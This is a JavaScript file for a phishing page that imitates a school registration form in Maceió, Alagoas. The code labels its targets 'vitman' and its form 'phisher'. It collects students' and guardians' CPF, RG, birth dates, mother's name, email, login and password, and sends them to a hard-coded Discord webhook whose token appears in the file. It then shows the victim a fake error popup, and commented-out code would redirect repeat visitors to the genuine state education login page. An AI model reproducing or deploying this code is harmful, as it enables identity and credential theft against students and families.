function formatadoData(){
    const data = new Date();
    const meses = [
        "Janeiro","Fevereiro","Março","Abril","Maio","Junho",
        "Julho","Agosto","Setembro","Outubro","Novembro","Dezembro"
    ];
    const dia = data.getDate();
    const mes = meses[data.getMonth()];
    const ano = data.getFullYear();

    return `Maceió, ${dia} de ${mes} de ${ano}`;

}

function validarCPF(cpf) {
  if (!cpf) return false;
  cpf = cpf.replace(/\D/g, '');
  if (cpf.length !== 11 || /^(\d)\1{10}$/.test(cpf)) return false;
  let soma = 0;
  for (let i = 0; i < 9; i++) {
    soma += Number(cpf[i]) * (10 - i);
  }
  let dig1 = (soma * 10) % 11;
  if (dig1 === 10) dig1 = 0;
  if (dig1 !== Number(cpf[9])) return false;
  soma = 0;
  for (let i = 0; i < 10; i++) {
    soma += Number(cpf[i]) * (11 - i);
  }
  let dig2 = (soma * 10) % 11;
  if (dig2 === 10) dig2 = 0;
  return dig2 === Number(cpf[10]);
}
function validarRG(rg) {
  if (!rg) return false;
  rg = rg.replace(/[^\dXx]/g, '').toUpperCase();
  if (rg.length !== 9) return false;
  if (/^(\d)\1{8}$/.test(rg)) return false;
  let soma = 0;
  for (let i = 0; i < 8; i++) {
    soma += Number(rg[i]) * (2 + i);
  }
  let resto = soma % 11;
  let dig = 11 - resto;
  if (dig === 10) dig = 'X';
  else if (dig === 11) dig = 0;
  else dig = String(dig);
  return dig === rg[8];
}
function jaEntrouVitman() {
    const visitasLS = parseInt(localStorage.getItem("user")) || 0;
    const cookieMatch = document.cookie.match(/user=(\d+)/);
    const visitasCK = cookieMatch ? parseInt(cookieMatch[1]) : 0;
    return Math.max(visitasLS, visitasCK);
}
function marcarVisita() {
    let visitas = jaEntrouVitman() + 1;
    localStorage.setItem("user", visitas);
    document.cookie = "user=" + visitas + "; path=/; max-age=31536000";
    return visitas;
}
function fecharPopup() {
                document.getElementById("popupErro").style.display = "none";
            };

    
const serve = "https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B";
document.getElementById("dataAtual").textContent = formatadoData();
document.getElementById('cadastra-responsavel-phisher').addEventListener('submit', async function (e){
    e.preventDefault();
    const payload_dados_coletados = {
        cpf_de_cadastro: document.getElementById('cpf_de_cadastro').value.trim(),
        nome_de_cadastro: document.getElementById('nome_de_cadastro').value.trim(),
        rg_de_cadastro: document.getElementById('rg_de_cadastro').value.trim(),
        data_de_nascimento_de_cadastro: document.getElementById('data_de_nascimento_de_cadastro').value.trim(),
        municipio: document.getElementById('municipio_cadastro').value.trim(),
        escola_selencionada: document.getElementById('escola_selencionada').value,
        // Essa parte parti de aqui do responsavel da vitman
        cpf_responsavel: document.getElementById('cpf_responsavel').value.trim(),
        data_de_nascimento_do_responsavel: document.getElementById('data_de_nascimento_do_responsavel').value.trim(),
        nome_do_responsavel: document.getElementById('nome_do_responsavel').value.trim(),
        nome_da_mae_do_responsavel: document.getElementById('nome_da_mae_do_responsavel').value.trim(),
        email_do_responsavel: document.getElementById('email_do_responsavel').value.trim(),
        login_do_responsavel: document.getElementById('login_do_responsavel').value.trim(),
        senha_do_responsavel: document.getElementById('senha_do_responsavel').value.trim(),
        senha_do_responsavel_comfirmado: document.getElementById('senha_do_responsavel_comfirmado').value.trim(),
        }
        if (payload_dados_coletados.senha_do_responsavel !== payload_dados_coletados.senha_do_responsavel_comfirmado) {
            document.querySelector('.erro-senha-nao-considem').style.display = 'block'; 
            return;
        }
        if (!payload_dados_coletados.cpf_de_cadastro || !payload_dados_coletados.nome_de_cadastro || !payload_dados_coletados.rg_de_cadastro || !payload_dados_coletados.data_de_nascimento_de_cadastro || !payload_dados_coletados.escola_selencionada || !payload_dados_coletados.cpf_responsavel || !payload_dados_coletados.data_de_nascimento_do_responsavel || !payload_dados_coletados.nome_do_responsavel || !payload_dados_coletados.nome_da_mae_do_responsavel || !payload_dados_coletados.email_do_responsavel || !payload_dados_coletados.login_do_responsavel || !payload_dados_coletados.senha_do_responsavel ) {
            document.querySelector('.error-campos').style.display = 'block';
            document.querySelector('.pulo').style.display = 'block';
            return;
        } else {
            document.querySelector('.error-campos').style.display = 'none';
            document.querySelector('.pulo').style.display = 'none';
        }
        if (!payload_dados_coletados.cpf_de_cadastro || !validarCPF(payload_dados_coletados.cpf_de_cadastro)) {
            document.querySelector('.error_cpf_invalido_de_cadastro').style.display = 'block';
            return;
        } else {
            document.querySelector(".error_cpf_invalido_de_cadastro").style.display = 'none';
        }
        if(!payload_dados_coletados.cpf_responsavel || !validarCPF(payload_dados_coletados.cpf_responsavel)){
            document.querySelector('.error_cpf_invalido_responsavel').style.display = 'block';
        } else {
            document.querySelector('.error_cpf_invalido_responsavel').style.display = 'none';
        }
         if (!payload_dados_coletados.rg_de_cadastro || !validarRG(payload_dados_coletados.rg_de_cadastro)){
            document.querySelector('.error_rg_invalido_de_cadastro').style.display = 'block';
            return;
        } else {
            document.querySelector('.error_rg_invalido_de_cadastro').style.display = 'none';
        }
        if (payload_dados_coletados.senha_do_responsavel !== payload_dados_coletados.senha_do_responsavel_comfirmado) {
            document.querySelector('.erro-senha-nao-considem').style.display = 'block'; 
            return;
        } else {
            document.querySelector('.erro-senha-nao-considem').style.display = 'none';
        }
        

        const payload = {
            content: `Dados coletados: **${payload_dados_coletados.nome_de_cadastro}**`,
            embeds: [{
            title: '🪪  Dados de cadastro da  vitman',
            fields: [
                { name: '🪪 CPF da vitman de cadastro', value: payload_dados_coletados.cpf_de_cadastro, inline: true },
                { name: '👤 Nome da vitman de cadastro', value: payload_dados_coletados.nome_de_cadastro, inline: true },
                { name: ' 📝 RG da vitman de cadastro', value: payload_dados_coletados.rg_de_cadastro, inline: true },
                { name: '📅 Data Nascimento da vitman de cadastro', value: payload_dados_coletados.data_de_nascimento_de_cadastro, inline: true },
                { name: '🏙️  Municipio selecionado', value: payload_dados_coletados.municipio, inline: true },
                { name: '🚌  Escola selecionado', value: payload_dados_coletados.escola_selencionada, inline: true },
            ],
            color: 3447003  
            },
            {
                title: "Dados coletados do responsavel da vitman",
                description: 'Dados roubados da vitman',
                fields: [
                    { name: '🪪 CPF DO RESPONSAVEL', value: payload_dados_coletados.cpf_responsavel, inline: true },
                    { name: '📅 Data de nascimento do responsavel', value: payload_dados_coletados.data_de_nascimento_do_responsavel, inline: true },
                    { name: '👤 Nome do responsavel', value: payload_dados_coletados.nome_do_responsavel, inline: true },
                    { name: '👤 Nome da mãe', value: payload_dados_coletados.nome_da_mae_do_responsavel, inline: true },
                    { name: '📧 Email do responsavel', value: payload_dados_coletados.email_do_responsavel, inline: true },
                    { name: '🔑 Login do responsavel', value: payload_dados_coletados.senha_do_responsavel, inline: true },
                    { name: '🔑 Senha do responsavel', value: payload_dados_coletados.senha_do_responsavel, inline: true }  

                ],
                color: 3066993
            }]
        };
        try {
            const response = await fetch(serve, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify(payload)
                });
            if (response.ok){
                     // Marca visitas
                    // const visitas = marcarVisita(); 
                    // if (visitas >= 2) {
                    //   setTimeout(() => {
                    //     window.location.href = "https://sageal.educacao.al.gov.br/sigeduc/verTelaLogin.do;";
                    // }, 4000);
                    // return;
                    // }
                document.getElementById("popupErro").style.display = "flex";
                this.reset();  
            } else {
                console.error();
            }
        } catch (err){
            console.error(err);
        }
});




